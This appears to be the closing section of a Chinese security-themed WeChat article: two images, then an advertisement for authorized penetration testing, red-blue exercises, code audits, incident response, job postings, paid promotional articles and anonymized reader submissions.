![图片](https://mmbiz.qpic.cn/sz_mmbiz_jpg/I2dhkmhKrSYrpttcreMQgiaHW9zPxzlZfMiaEYs3A0hHD4rNIh6JFicYaj523JpE2c8ClwatviaBp35Wicks6WTwnmicteewBYzvCrmT4HzegLbog/640?wx_fmt=jpeg&watermark=1&wxfrom=5&wx_lazy=1&tp=webp#imgIndex=3 "")  
  
  
![图片](https://mmbiz.qpic.cn/mmbiz_jpg/I2dhkmhKrSYap6b7SvYekQJGvzXIw8zvXOc1OqZjeH2lckicfSk2QpTnujKhzZt3XYibQWxZ6Hw5INpCehF42xPQrc5qVrrSiaoMDo2Bic8yKHY/640?wx_fmt=other&from=appmsg&watermark=1&wxfrom=5&wx_lazy=1&tp=webp#imgIndex=25 "")  
## 3、其他合作（合法合规）  
  
1、承接红蓝攻防、渗透、安全意识培训、基线核查及加固、应急响应、重保防守、代码审计等安全项目（须授权），需要攻防团队或岗位招聘都可代发、代招（灰黑勿扰）；  
  
2、各位安全老板需要文章推广的请私聊，承接合法合规推广文章发布，可直发、可按产品编辑推广；  
合作、推广代发、安全项目、岗位代招均可发布；  
  
3、接受脱敏投稿,送一年知识星球及礼包。  
  
